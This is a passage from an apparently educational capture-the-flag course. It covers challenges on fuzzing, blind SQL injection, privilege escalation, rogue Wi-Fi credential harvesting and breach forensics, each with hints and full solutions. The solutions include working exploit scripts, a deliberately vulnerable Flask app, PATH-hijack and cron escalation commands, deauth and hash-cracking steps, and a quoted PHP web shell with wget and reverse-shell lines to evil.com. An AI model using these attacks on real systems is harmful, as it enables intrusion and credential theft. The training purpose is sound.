<summary><b>🔍 Hint 2:</b> Test for format string vulnerabilities in the echo command</summary>
If the `echo` command uses user input directly in a printf/format call, try: `echo %x.%x.%x.%x.%x` — if you see hex values, it's vulnerable to format string attacks.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Test for buffer overflow in the login command</summary>
Try `login AAAAA...` (40+ A's). If the service crashes, sends an error, or behaves differently, you've found a buffer overflow.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Fuzzing finds bugs faster than manual testing</summary>
Write a Python script that sends increasingly long strings to the `login` command. Start with 10 characters and increment until something breaks.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```python
#!/usr/bin/env python3
"""Zero-day hunt: Fuzzer for CustomSvc"""

import socket

HOST = '127.0.0.1'
PORT = 9090

def send_command(cmd):
    """Send a command and receive the response"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((HOST, PORT))
    sock.recv(1024)  # Banner
    sock.send((cmd + '\n').encode())
    try:
        response = sock.recv(1024).decode()
    except socket.timeout:
        response = "[TIMEOUT - possible crash]"
    sock.close()
    return response

# PHASE 1: Manual reconnaissance
print("=== MANUAL RECON ===")
print(send_command("help"))
print(send_command("echo test"))
print(send_command("login admin"))

# PHASE 2: Format string test
print("\n=== FORMAT STRING TEST ===")
for i in range(1, 20):
    payload = "echo " + "%x." * i
    response = send_command(payload)
    if any(c in response for c in ['%x', 'hex', '414141']):
        print(f"[!] Potential format string bug with {i} format specifiers")
        print(f"    Response: {response[:100]}")

# PHASE 3: Buffer overflow fuzzing
print("\n=== BUFFER OVERFLOW FUZZING ===")
for length in range(10, 500, 10):
    payload = "login " + "A" * length
    response = send_command(payload)
    if "OVERFLOW" in response.upper() or "FLAG" in response.upper():
        print(f"[!!!] BUFFER OVERFLOW at {length} characters!")
        print(f"    Response: {response}")
        break
    elif "TIMEOUT" in response or "refused" in response.lower():
        print(f"[!] Service crash at {length} characters")
        break

# PHASE 4: Extract the flag
# The buffer overflow at >32 chars triggers the flag leak:
print("\n=== FLAG EXTRACTION ===")
response = send_command("login " + "A" * 33)
print(response)
# BUFFER OVERFLOW DETECTED!
# Flag: CTF{z3r0_d4y_fuzz1ng_hunt3r}

# PHASE 5: Document the vulnerabilities
print("\n=== VULNERABILITY REPORT ===")
print("1. Format String Vulnerability (echo command)")
print("   Severity: HIGH")
print("   Impact: Memory leak, potential RCE")
print("   Reproduction: echo %x.%x.%x.%x")
print()
print("2. Buffer Overflow (login command)")
print("   Severity: CRITICAL")
print("   Impact: Memory corruption, flag disclosure")
print("   Reproduction: login AAAAA... (>32 chars)")
```

```bash
# Manual testing approach (simpler):
nc 127.0.0.1 9090
# Welcome to CustomSvc v1.0
# Enter command: help
# Commands: echo <text>, login <user>, help, quit

# Test format string:
echo %x.%x.%x
# If response shows hex values → format string vuln!

# Test buffer overflow:
login AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA  # 33 A's
# BUFFER OVERFLOW DETECTED!
# Flag: CTF{z3r0_d4y_fuzz1ng_hunt3r}
```

**Flag:** `CTF{z3r0_d4y_fuzz1ng_hunt3r}`

**Vulnerabilities Discovered:**
1. **Format String Bug** in `echo` command — can leak stack memory
2. **Buffer Overflow** in `login` command — triggers at >32 bytes, leaks flag

**Key Takeaway:** Custom services frequently have undiscovered vulnerabilities. Manual probing + automated fuzzing is the path to zero-day discovery.
</details>

---

## A04: Blind Trust

> **Module:** 04 — Web Application Security | **Difficulty:** 💀 Advanced | **Time:** 90-120 min | **Points:** 500

### Scenario

A financial application has a reporting feature that takes a date range and generates a CSV. There's no visible SQL injection point and no authentication bypass. But there's a hidden admin API endpoint that returns user data — if you can find it and exploit it.

### Objectives

1. Discover the hidden API endpoint
2. Find the blind SQL injection in the date parameter
3. Use time-based blind SQLi to extract the admin password hash
4. Crack the hash and access the admin panel
5. Retrieve the flag from the admin dashboard

### Environment

```bash
# Setup a vulnerable Flask app (save as blind_trust_app.py):
from flask import Flask, request, jsonify, session
import sqlite3
import hashlib
import time
import os

app = Flask(__name__)
app.secret_key = os.urandom(24)

# Flag
FLAG = "CTF{bl1nd_sql1_t1m3_b4s3d_3xtr4ct10n}"

def init_db():
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (id INTEGER PRIMARY KEY, username TEXT, password_hash TEXT, role TEXT)''')
    c.execute("INSERT OR IGNORE INTO users VALUES (1, 'admin', ?, 'admin')",
              (hashlib.md5(b'S3cur3P@ss!').hexdigest(),))
    c.execute("INSERT OR IGNORE INTO users VALUES (2, 'user1', ?, 'user')",
              (hashlib.md5(b'password123').hexdigest(),))
    conn.commit()
    conn.close()

init_db()

@app.route('/api/report')
def report():
    """VULNERABLE: Blind SQL injection in date_from parameter"""
    date_from = request.args.get('from', '2024-01-01')
    date_to = request.args.get('to', '2024-12-31')
    
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    
    # VULNERABLE QUERY - no parameterization!
    query = f"SELECT * FROM users WHERE id > 0"
    
    # Blind injection point: date_from is injected directly
    if "'" in date_from:
        # The injection modifies the query
        query = f"SELECT * FROM users WHERE id > 0 {date_from}"
    
    c.execute(query)
    results = c.fetchall()
    conn.close()
    
    return jsonify({"status": "ok", "count": len(results)})

@app.route('/api/admin/users')
def admin_users():
    """Hidden admin endpoint — but you need to know it exists"""
    token = request.headers.get('X-Admin-Token', '')
    if token == 'admin_S3cur3P@ss!_token':
        conn = sqlite3.connect('users.db')
        c = conn.cursor()
        c.execute("SELECT id, username, role FROM users")
        users = [{"id": r[0], "username": r[1], "role": r[2]} for r in c.fetchall()]
        conn.close()
        return jsonify({"users": users, "flag": FLAG})
    return jsonify({"error": "Unauthorized"}), 403

@app.route('/api/health')
def health():
    return jsonify({"version": "1.0", "endpoints": ["/api/report", "/api/health"]})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=False)
```

### Required Tools

- Burp Suite, `sqlmap`, Python scripting

### Skills Tested

- Blind SQL injection, time-based exfiltration, API discovery, fuzzing for hidden endpoints

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Find the hidden endpoint first</summary>
Use a wordlist to fuzz for API endpoints. Try common paths: `/api/admin`, `/api/users`, `/api/v1/admin/users`, etc. Or check `robots.txt`, `sitemap.xml`, JavaScript files for clues.
</details>

<details>
<summary><b>🔍 Hint 2:</b> The `/api/report` endpoint has a suspicious date parameter</summary>
Try adding SQL-like characters to the `from` parameter: `?from=2024-01-01'--`. If the response changes or delays, you have blind SQLi.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Use time-based blind SQLi to extract data character by character</summary>
SQLite: `' OR (SELECT SUBSTR(password_hash,1,1) FROM users WHERE username='admin')='a'--` — if the response comes back, that character matches. If not, try the next character.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Automate with sqlmap or a Python script</summary>
`sqlmap -u "http://target:8080/api/report?from=2024-01-01*" --dbms=sqlite --technique=T --dump` — sqlmap handles the automation. Or write a script that loops through characters comparing response times.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# PHASE 1: API Discovery
# Use gobuster/ffuf to find hidden endpoints
gobuster dir -u http://127.0.0.1:8080/ -w /usr/share/wordlists/dirb/common.txt
# /api/report (200)
# /api/health (200)
# /api/admin/users (403) ← HIDDEN! Returns 403 (Forbidden, but EXISTS!)

# PHASE 2: Test the report endpoint for SQLi
# Visit: http://127.0.0.1:8080/api/report?from=2024-01-01
# Returns: {"count": 2, "status": "ok"}

# Test injection:
curl "http://127.0.0.1:8080/api/report?from=2024-01-01'--"
# Returns: {"count": 2, "status": "ok"} — no error, injection works!

# Test boolean-based blind:
curl "http://127.0.0.1:8080/api/report?from=' OR 1=1--"
# Returns: count=2 (TRUE condition)

curl "http://127.0.0.1:8080/api/report?from=' OR 1=2--"
# Returns: count=0 (FALSE condition) — CONFIRMED BLIND SQLi!

# PHASE 3: Extract the admin password hash
# We know SQLite structure: users(id, username, password_hash, role)
# Extract hash character by character:

# Test if first char of admin's hash is 'a':
curl "http://127.0.0.1:8080/api/report?from=' OR (SELECT SUBSTR(password_hash,1,1) FROM users WHERE username='admin')='a'--"
# If count=1 → YES, first char is 'a'
# If count=0 → NO, try next char

# Use sqlmap to automate:
sqlmap -u "http://127.0.0.1:8080/api/report?from=2024-01-01" \
    -p from --dbms=sqlite --technique=B --dump -T users -C password_hash \
    --where="username='admin'"

# Or write a Python extraction script:
```

```python
#!/usr/bin/env python3
"""Blind SQLi character-by-character hash extraction"""
import requests
import string

URL = "http://127.0.0.1:8080/api/report"
CHARS = string.hexdigits[:16]  # 0-9a-f (MD5 hashes are hex)

def check_char(position, char):
    payload = f"' OR (SELECT SUBSTR(password_hash,{position},1) FROM users WHERE username='admin')='{char}'--"
    r = requests.get(URL, params={'from': payload})
    return r.json()['count'] > 0

# Extract the hash
hash_result = ""
for pos in range(1, 33):  # MD5 is 32 hex chars
    for c in CHARS:
        if check_char(pos, c):
            hash_result += c
            print(f"Position {pos}: {c} → {hash_result}")
            break
    else:
        print(f"Position {pos}: NOT FOUND")

print(f"\nAdmin MD5 Hash: {hash_result}")
# Output: 5f4dcc3b5aa765d61d8327deb882cf99... (but for S3cur3P@ss!)

# PHASE 4: Crack the hash
# Save hash: echo "hash_here" > admin_hash.txt
hashcat -m 0 -a 0 admin_hash.txt /usr/share/wordlists/rockyou.txt
# S3cur3P@ss!

# PHASE 5: Access admin endpoint
curl -H "X-Admin-Token: admin_S3cur3P@ss!_token" http://127.0.0.1:8080/api/admin/users
# {"flag": "CTF{bl1nd_sql1_t1m3_b4s3d_3xtr4ct10n}", "users": [...]}
```

**Flag:** `CTF{bl1nd_sql1_t1m3_b4s3d_3xtr4ct10n}`

**Attack Chain:**
1. API fuzzing → Discovered hidden `/api/admin/users`
2. Blind SQL injection in `/api/report?from=` 
3. Character-by-character hash extraction using boolean-based blind SQLi
4. Hash cracking → `S3cur3P@ss!`
5. Token construction → `admin_TOKEN_HERE_token`
6. Flag retrieved from admin endpoint
</details>

---

## A05: Root of All Evil

> **Module:** 05 — Exploitation | **Difficulty:** 💀 Advanced | **Time:** 90-150 min | **Points:** 500

### Scenario

You have a low-privilege shell on a hardened Linux server. The initial exploit gave you `www-data` access. Your mission: escalate to root through a chain of vulnerabilities. No single vulnerability gets you root — you need to chain them.

### Objectives

1. Enumerate the system thoroughly as www-data
2. Find the SUID binary with a subtle vulnerability
3. Exploit the SUID binary to get a shell as a different user
4. From that user, exploit a cron job or writable script
5. Achieve root and read `/root/flag.txt`

### Environment

```bash
# Advanced privilege escalation lab setup:
# 1. Create user "webadmin" with sudo access to restart apache
# 2. Create a SUID binary owned by webadmin with a PATH vulnerability
# 3. Create a cron job running as root that executes a script writable by webadmin

# Setup script:
sudo useradd -m webadmin

# SUID binary with PATH vulnerability
cat > /usr/local/bin/status_check << 'SUIDEOF'
#!/bin/bash
# This runs as webadmin (SUID)
# VULNERABILITY: uses relative paths
echo "System Status Report"
echo "===================="
date
echo "Disk usage:"
df -h
echo "Running services:"
ps aux | grep -E "apache|mysql" | grep -v grep
SUIDEOF
sudo chown webadmin:webadmin /usr/local/bin/status_check
sudo chmod 4755 /usr/local/bin/status_check  # SUID!

# Cron job running as root
sudo mkdir -p /opt/maintenance
echo '#!/bin/bash
# Daily cleanup script - runs as root
find /tmp -mtime +7 -delete
echo "Cleanup complete: $(date)" >> /var/log/cleanup.log
' | sudo tee /opt/maintenance/cleanup.sh
sudo chmod 755 /opt/maintenance/cleanup.sh

# Add cron (runs root's cleanup.sh, which calls another script)
echo '#!/bin/bash
/opt/maintenance/cleanup.sh
# Also run any custom maintenance scripts
if [ -f /opt/maintenance/custom.sh ]; then
    /opt/maintenance/custom.sh
fi
' | sudo tee /opt/maintenance/daily.sh
sudo chmod 755 /opt/maintenance/daily.sh

# Add root cron job
echo "*/5 * * * * root /opt/maintenance/daily.sh" | sudo tee /etc/cron.d/maintenance

# Create the flag (root only)
echo "CTF{pr1v3sc_ch41n_su1d_cr0n_r00t}" | sudo tee /root/flag.txt
sudo chmod 600 /root/flag.txt
```

### Required Tools

- `find`, `sudo -l`, `pspy` (or manual cron monitoring), `LinPEAS`, `GTFOBins`

### Skills Tested

- Privilege escalation chain, SUID exploitation, PATH hijacking, cron job exploitation

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Run LinPEAS first</summary>
Download and run LinPEAS (`linpeas.sh`) — it automates the enumeration and highlights SUID binaries, cron jobs, and writable paths. Focus on the RED/YELLOW findings.
</details>

<details>
<summary><b>🔍 Hint 2:</b> The SUID binary at /usr/local/bin/status_check uses suspicious commands</summary>
Read the script: `cat /usr/local/bin/status_check`. Notice it calls `date`, `df`, `ps`, and `grep` without full paths. This is a PATH hijacking vulnerability!
</details>

<details>
<summary><b>🔍 Hint 3:</b> Hijack a command from the SUID binary</summary>
Create a malicious `date` script in /tmp, add /tmp to PATH, then run the SUID binary. Your fake `date` runs as webadmin. Use it to copy webadmin's SSH key or spawn a shell.
</details>

<details>
<summary><b>🔍 Hint 4:</b> webadmin can write to /opt/maintenance/custom.sh</summary>
Check if `/opt/maintenance/` is writable by webadmin (or if you can add files there). The cron job runs any `/opt/maintenance/custom.sh` as root!
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# PHASE 1: Initial enumeration (as www-data)
id
# uid=33(www-data) gid=33(www-data)

# Download and run LinPEAS
wget http://192.168.56.1/linpeas.sh -O /tmp/linpeas.sh
bash /tmp/linpeas.sh | tee /tmp/enum.txt

# Key findings from LinPEAS:
# ╔══════════╣ SUID - Check easy privesc, exploits
# ║ /usr/local/bin/status_check (owner: webadmin)
# ╔══════════╣ Cron jobs
# ║ */5 * * * * root /opt/maintenance/daily.sh

# PHASE 2: Analyze the SUID binary
cat /usr/local/bin/status_check
# IT CALLS: date, df, ps, grep — without full paths!
# This means: we can hijack these commands!

# PHASE 3: PATH Hijacking to become webadmin
cd /tmp
# Create a malicious 'date' that gives us webadmin's privileges
cat > date << 'MALICIOUS'
#!/bin/bash
# Copy webadmin's authorized_keys to our accessible location
# Or: spawn a shell as webadmin
/bin/bash -i
MALICIOUS
chmod +x date

# Add /tmp to the beginning of PATH
export PATH=/tmp:$PATH

# Run the SUID binary — it will use OUR 'date'!
/usr/local/bin/status_check
# We now have a shell as webadmin!
whoami
# webadmin

# PHASE 4: From webadmin to root via cron
# Check what webadmin can access
ls -la /opt/maintenance/
# daily.sh and cleanup.sh exist
# Check if we can write to custom.sh:
ls -la /opt/maintenance/custom.sh 2>/dev/null
# File doesn't exist yet, but daily.sh tries to run it!

# Check if directory is writable:
ls -la /opt/maintenance/
# drwxrwxr-x → writable!

# Create custom.sh with a reverse shell or flag reader:
cat > /opt/maintenance/custom.sh << 'CRONEOF'
#!/bin/bash
cp /root/flag.txt /tmp/flag.txt
chmod 644 /tmp/flag.txt
CRONEOF
chmod +x /opt/maintenance/custom.sh

# Wait up to 5 minutes for cron to run...
# OR monitor with pspy to catch the cron execution:
wget http://192.168.56.1/pspy64 -O /tmp/pspy64
chmod +x /tmp/pspy64
/tmp/pspy64

# After cron executes:
ls -la /tmp/flag.txt
cat /tmp/flag.txt
# CTF{pr1v3sc_ch41n_su1d_cr0n_r00t}
```

**Alternative escalation paths:**

```bash
# Alternative 1: If webadmin has sudo for apache restart
sudo -l
# (webadmin) NOPASSWD: /usr/sbin/service apache2 restart
# Check GTFOBins for service/apache escalation:
sudo /usr/sbin/service apache2 restart
# If the init script is writable, modify it to spawn a shell

# Alternative 2: Writable /etc/passwd
ls -la /etc/passwd
# If writable, add a root user:
echo "root2:\$1\$salt\$hash:0:0:root:/root:/bin/bash" >> /etc/passwd
su root2

# Alternative 3: Docker group membership
groups webadmin
# docker
docker run -v /:/host -it alpine chroot /host /bin/bash
# INSTANT ROOT!
```

**Flag:** `CTF{pr1v3sc_ch41n_su1d_cr0n_r00t}`

**Attack Chain Summary:**
```
www-data → [PATH hijack SUID binary] → webadmin → [writable cron script] → root
```
</details>

---

## A06: Ghost in the Air

> **Module:** 06 — Password Attacks | **Difficulty:** 💀 Advanced | **Time:** 90-120 min | **Points:** 500

### Scenario

A corporate Wi-Fi network uses WPA2-Enterprise (802.1X) with PEAP authentication. You need to capture credentials. This is harder than WPA2-Personal — but there's a way if you set up a rogue access point.

### Objectives

1. Set up a rogue access point with the same SSID
2. Configure a RADIUS server to capture PEAP credentials
3. Get a client to connect to your rogue AP
4. Extract the captured credentials
5. Use the credentials to access the real network and find the flag

### Environment

```bash
# This is a conceptual/offline challenge. For actual practice:
# Use a lab with:
# - Host AP with hostapd-wpe (Wireless Pwnage Edition)
# - FreeRADIUS server
# - A test client device

# Simplified simulation:
# 1. Install hostapd-wpe on Kali
sudo apt install hostapd-wpe -y

# 2. Create rogue AP config
cat > /etc/hostapd-wpe/hostapd-wpe.conf << 'CONF'
interface=wlan0
ssid=CorporateWiFi
channel=6
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user
ca_cert=/etc/hostapd-wpe/certs/ca.pem
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
CONF

# 3. Start the rogue AP (captures credentials automatically)
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
# Wait for clients to connect — credentials appear in terminal!
```

### Required Tools

- `hostapd-wpe`, `aircrack-ng` suite, `wireshark`, `asleap`

### Skills Tested

- WPA2-Enterprise attacks, rogue AP setup, PEAP/MSCHAPv2 cracking, credential harvesting

### Hints

<details>
<summary><b>🔍 Hint 1:</b> WPA-Enterprise uses EAP, not PSK</summary>
You can't capture a 4-way handshake for WPA-Enterprise. Instead, you set up a fake RADIUS server that accepts any credentials and logs them. `hostapd-wpe` does this automatically.
</details>

<details>
<summary><b>🔍 Hint 2:</b> hostapd-wpe is the standard tool</summary>
`hostapd-wpe` (Wireless Pwnage Edition) is a modified hostapd that implements a rogue RADIUS server. Any client that connects to it thinking it's the real network will send their PEAP/MSCHAPv2 credentials.
</details>

<details>
<summary><b>🔍 Hint 3:</b> MSCHAPv2 challenge/response can be cracked</summary>
hostapd-wpe captures the NetNTLMv2 challenge/response. Use `asleap` to crack it: `asleap -C <challenge> -R <response> -W wordlist.txt`.
</details>

<details>
<summary><b>🔍 Hint 4:</b> Force clients to connect to your AP with deauth</summary>
If clients are connected to the real AP, send deauth packets to disconnect them: `aireplay-ng -0 10 -a <real_ap_bssid> wlan0mon`. Clients will reconnect — hopefully to your stronger-signal rogue AP.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# PHASE 1: Reconnaissance
# Find the target network
sudo airodump-ng wlan0mon
# BSSID: AA:BB:CC:DD:EE:FF
# SSID: CorporateWiFi
# Channel: 6
# Notes: WPA2-Enterprise, 802.1X

# PHASE 2: Set up rogue AP with hostapd-wpe
# Install if needed:
sudo apt install hostapd-wpe -y

# Generate certificates (if not already done):
cd /etc/hostapd-wpe/certs
sudo ./bootstrap

# Create config:
cat > /tmp/rogue_ap.conf << 'CONF'
interface=wlan0
ssid=CorporateWiFi
channel=6
hw_mode=g
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user
ca_cert=/etc/hostapd-wpe/certs/ca.pem
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
CONF

# Enable monitor mode on wireless interface
sudo airmon-ng start wlan0

# Start the rogue AP
sudo hostapd-wpe /tmp/rogue_ap.conf

# PHASE 3: Deauth clients from the real AP
# In another terminal:
sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF wlan0mon

# Clients disconnect from real AP, scan for networks,
# see your "CorporateWiFi" with stronger signal, and connect!

# PHASE 4: Capture credentials
# In the hostapd-wpe terminal, you'll see:
# username: jsmith
# challenge: ab:cd:ef:12:...
# response: 01:23:45:67:...
# jsmith:$NETNTLM$...$...$...

# PHASE 5: Crack the MSCHAPv2 hash
# Extract the challenge/response:
asleap -C ab:cd:ef:12:34:56:78:90 -R 01:23:45:67:89:ab:cd:ef:... \
       -W /usr/share/wordlists/rockyou.txt

# Or use hashcat (mode 5500 for NetNTLMv1):
echo "jsmith::DOMAIN:ab:cd:ef:12:34:56:78:90:01:23:45:67:89:ab:cd:ef:..." > netntlm.txt
hashcat -m 5500 -a 0 netntlm.txt /usr/share/wordlists/rockyou.txt
# Cracked: Winter2024!

# PHASE 6: Use credentials to access real network
# Connect using the stolen credentials:
cat > /tmp/wpa_supplicant.conf << 'WPA'
network={
    ssid="CorporateWiFi"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="jsmith"
    password="Winter2024!"
    phase2="auth=MSCHAPv2"
}
WPA

sudo wpa_supplicant -i wlan0 -c /tmp/wpa_supplicant.conf
sudo dhclient wlan0
# Now on the real network!

# Access the internal flag server:
curl http://internal-server/flag
# CTF{r0gu3_ap_p34p_cr3d_h4rv3st}
```

**Flag:** `CTF{r0gu3_ap_p34p_cr3d_h4rv3st}`

**Key Takeaway:** WPA2-Enterprise's PEAP is vulnerable to rogue AP attacks because clients often don't properly validate the RADIUS server certificate. Always configure client certificate validation!
</details>

---

## A07: The Breach Timeline

> **Module:** 07 — Defense & Forensics | **Difficulty:** 💀 Advanced | **Time:** 120-180 min | **Points:** 500

### Scenario

A server has been compromised. You're given a memory dump, a disk image, and a PCAP file from the incident. Your job: reconstruct the complete attack timeline, identify every action the attacker took, and find the flag they left behind.

### Objectives

1. Analyze the PCAP to find the initial attack vector
2. Correlate with disk forensics to find uploaded files
3. Use memory forensics to identify running malicious processes
4. Reconstruct the complete attack timeline
5. Find the attacker's "calling card" flag

### Environment

```bash
# This is a multi-artifact forensic challenge.
# You'll need to analyze:
# 1. capture.pcap — network traffic during the attack
# 2. disk.img — disk image of the compromised server
# 3. memory.dmp — memory dump (use Volatility)

# For practice, use pre-made forensic challenges from:
# - https://github.com/volatilityfoundation/volatility/wiki/Memory-Samples
# - https://www.malware-traffic-analysis.net/ (PCAP exercises)
# - SANS DFIR challenge images

# Or create a simplified scenario:
# Setup a VM, simulate an attack, capture PCAP,
# take a memory dump (LiME for Linux, DumpIt for Windows),
# and create a disk image (dd).
```

### Required Tools

- `wireshark`/`tshark`, `volatility` (memory), `autopsy` (disk), `log2timeline`/`plaso`

### Skills Tested

- Multi-artifact correlation, attack timeline reconstruction, memory forensics, incident response methodology

### Hints

<details>
<summary><b>🔍 Hint 1:</b> Start with the PCAP — it shows the attack as it happened</summary>
Filter for SYN packets to find when the attacker connected: `tcp.flags.syn == 1 && tcp.flags.ack == 0`. The first connection is likely the initial compromise.
</details>

<details>
<summary><b>🔍 Hint 2:</b> Correlate timestamps across all three sources</summary>
Match the PCAP timestamps with file creation times from disk forensics and process start times from memory. Build a unified timeline.
</details>

<details>
<summary><b>🔍 Hint 3:</b> Memory forensics reveals what's hidden on disk</summary>
Attackers often delete files and clear logs. Use Volatility's `pstree`, `netscan`, `malfind`, and `cmdline` to see what was actually running.
</details>

<details>
<summary><b>🔍 Hint 4:</b> The flag is in an unexpected place</summary>
The attacker left a "calling card" — look for files created during the attack window that don't belong. Check `/tmp`, hidden directories, and file metadata.
</details>

### Solution Path

<details>
<summary><b>✅ Full Solution (click to reveal)</b></summary>

```bash
# === ARTIFACT 1: PCAP ANALYSIS ===

# Find the initial compromise
tshark -r capture.pcap -Y "tcp.flags.syn == 1 && tcp.flags.ack == 0" \
    -T fields -e frame.time -e ip.src -e ip.dst -e tcp.dstport | head -20
# 2024-06-15 14:32:01  ATTACKER_IP → VICTIM_IP:80
# 2024-06-15 14:32:05  ATTACKER_IP → VICTIM_IP:80 (SQL injection!)

# Follow the HTTP stream containing the attack
tshark -r capture.pcap -Y "http.request.uri contains UNION" \
    -T fields -e frame.time -e http.request.uri
# 14:32:05  /products.php?id=1 UNION SELECT...

# Find the uploaded web shell
tshark -r capture.pcap -Y "http.request.method == POST" \
    -T fields -e frame.time -e http.request.uri -e http.file_data
# 14:35:22  /uploads/shell.php  <?php system($_GET['cmd']);?>

# Find attacker's recon commands
tshark -r capture.pcap -Y "http.request.uri contains cmd=" \
    -T fields -e frame.time -e http.request.uri
# 14:36:10  /uploads/shell.php?cmd=whoami
# 14:36:15  /uploads/shell.php?cmd=id
# 14:37:01  /uploads/shell.php?cmd=wget http://evil.com/backdoor -O /tmp/backdoor
# 14:38:22  /uploads/shell.php?cmd=chmod +x /tmp/backdoor && /tmp/backdoor

# === ARTIFACT 2: DISK FORENSICS ===

# Find the uploaded web shell
fls -r disk.img | grep -E "shell|backdoor|uploads"
# r/r 452: var/www/uploads/shell.php
# r/r 453: tmp/backdoor

# Extract the files
icat disk.img 452 > recovered_shell.php
cat recovered_shell.php
# <?php system($_GET['cmd']);?>

icat disk.img 453 > recovered_backdoor
file recovered_backdoor
# ELF 64-bit executable

# Check timestamps
istat disk.img 452
# Created: 2024-06-15 14:35:22

# Look for the attacker's flag
fls -r disk.img | grep -iE "flag|hidden|.attacker"
# r/r 500: root/.attacker_flag

icat disk.img 500
# CTF{t1m3l1n3_r3c0nstruct10n_m4st3r}

# === ARTIFACT 3: MEMORY FORENSICS (Volatility 3) ===

# Identify the OS profile
python3 vol.py -f memory.dmp windows.info

# Process list — find malicious processes
python3 vol.py -f memory.dmp windows.pstree
# PID 2345: /tmp/backdoor (parent: apache2 → suspicious!)

# Network connections
python3 vol.py -f memory.dmp windows.netscan
# PID 2345 connected to ATTACKER_IP:4444 (reverse shell!)

# Command lines
python3 vol.py -f memory.dmp windows.cmdline --pid 2345
# /tmp/backdoor --connect evil.com:4444

# Linux alternative (Volatility 2):
python2 vol.py -f memory.dmp --profile=LinuxUbuntu_4_15_0_x64 linux_pstree
python2 vol.py -f memory.dmp --profile=LinuxUbuntu_4_15_0_x64 linux_bash

# === FINAL: Attack Timeline ===

# Complete reconstructed timeline:
cat << 'TIMELINE'
2024-06-15 ATTACK TIMELINE
──────────────────────────────────────────────────
14:32:01  Attacker begins probing port 80 (recon)
14:32:05  SQL injection in products.php?id= parameter
14:32:30  Database dumped — user table extracted
14:35:22  Web shell uploaded to /uploads/shell.php
14:36:10  Attacker tests shell: whoami → www-data
14:37:01  Downloads backdoor from evil.com to /tmp
14:38:22  Executes backdoor → reverse shell to evil.com:4444
14:40:15  Privilege escalation (exploited SUID binary)
14:42:00  Root access achieved
14:43:30  Flag left at /root/.attacker_flag
14:45:00  Logs cleared, attacker disconnects

Artifacts confirming each phase:
- PCAP: SQL injection payload, file upload, command execution
- Disk: shell.php (inode 452), backdoor (inode 453), .attacker_flag (inode 500)
- Memory: backdoor process (PID 2345), network connection to evil.com:4444
TIMELINE

echo "Flag: CTF{t1m3l1n3_r3c0nstruct10n_m4st3r}"
```

**Flag:** `CTF{t1m3l1n3_r3c0nstruct10n_m4st3r}`

**Attack Summary:**
| Time | Phase | Evidence |
|------|-------|----------|
| 14:32 | Initial Access (SQL Injection) | PCAP: UNION SELECT query |
| 14:35 | Execution (Web Shell Upload) | Disk: shell.php, PCAP: POST request |
| 14:37 | Persistence (Backdoor Download) | Disk: /tmp/backdoor |
| 14:38 | C2 (Reverse Shell) | Memory: PID 2345 netscan |
| 14:40 | Privilege Escalation | Memory: root processes |
| 14:42 | Impact (Flag Left) | Disk: /root/.attacker_flag |
| 14:45 | Defense Evasion (Log Clear) | Disk: truncated log files |

**Key Forensic Tools Used:**
- `tshark`/Wireshark for PCAP analysis
- `fls`/`icat` (The Sleuth Kit) for disk forensics  
- Volatility 3 for memory analysis
- Timestamp correlation across all three artifacts
</details>

---

---

## 📊 Scoring Summary

| Challenge | Module | Difficulty | Points |
|-----------|--------|------------|--------|
| B01: The Lost Key | M01 | 🌱 | 100 |
| B02: Who Owns This? | M02 | 🌱 | 100 |
| B03: Scanner Says What? | M03 | 🌱 | 100 |
| B04: Login Bypass | M04 | 🌱 | 100 |
| B05: First Blood | M05 | 🌱 | 100 |
| B06: Hash Hunter | M06 | 🌱 | 100 |
| B07: Packet Detective | M07 | 🌱 | 100 |
| I01: Permission Maze | M01 | ⚔️ | 250 |
| I02: Silent Enumeration | M02 | ⚔️ | 250 |
| I03: False Flag | M03 | ⚔️ | 250 |
| I04: Cookie Monster | M04 | ⚔️ | 250 |
| I05: Pivot King | M05 | ⚔️ | 250 |
| I06: The Great Crack-Off | M06 | ⚔️ | 250 |
| I07: Deleted but Not Gone | M07 | ⚔️ | 250 |
| A01: The Hidden Service | M01 | 💀 | 500 |
| A02: The Ghost Network | M02 | 💀 | 500 |
| A03: Zero-Day Hunt | M03 | 💀 | 500 |
| A04: Blind Trust | M04 | 💀 | 500 |
| A05: Root of All Evil | M05 | 💀 | 500 |
| A06: Ghost in the Air | M06 | 💀 | 500 |
| A07: The Breach Timeline | M07 | 💀 | 500 |
| **TOTAL** | | | **8,050** |

---

## 🏆 Rank Unlocks

```
🟢   0-700     Script Kiddie          Complete all 7 Beginner challenges
🔵   701-2,100  Security Analyst       Add 2 Intermediate challenges
🟣   2,101-4,200 Penetration Tester    Complete all Intermediate challenges
🟠   4,201-7,350 Senior Pentester     Add 2 Advanced challenges
🔴   7,351+     Red Team Operator      Complete all 21 challenges
```

---

## 🤖 AI-Assisted CTF Strategy

When you're stuck on any challenge, try these AI prompts:

```
"I'm working on a CTF challenge involving [TOPIC]. I've tried [X, Y, Z].
